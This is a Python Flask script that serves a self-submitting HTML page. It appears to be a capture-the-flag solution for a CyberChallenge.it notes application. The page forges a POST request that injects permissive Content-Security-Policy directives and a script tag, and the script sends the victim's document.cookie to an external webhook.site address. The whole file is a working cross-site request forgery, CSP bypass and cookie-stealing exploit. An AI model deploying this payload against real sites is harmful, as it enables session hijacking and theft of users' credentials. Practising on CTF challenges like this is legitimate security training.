from flask import Flask, Response

app = Flask(__name__)

@app.route("/")
def exploit():
    return Response("""
    <!DOCTYPE html>
<html>
    <head>
    </head>
    <body>
        <h1>Ciao</h1>
            <form action="http://knowledge-notes.challs.cyberchallenge.it/new" method="post">
                <input type="text" name="image" value="http://; script-src-elem * 'unsafe-inline'; script-src-attr 'unsafe-inline'; connect-src *;">
                <input type="text" name="title" value="<script>fetch('https://webhook.site/872873c6-db3b-4a93-9ec7-de947a69a20a?flag=' + document.cookie)</script>">
                <input type="text" name="content" value="ciao">
                <input type="submit" value="Submit">
            </form>  


        <script>
            document.forms[0].submit()
        </script>
    </body>
</html>
    """, mimetype="text/html")

if __name__ == "__main__":
    app.run(host="0.0.0.0", port=8000)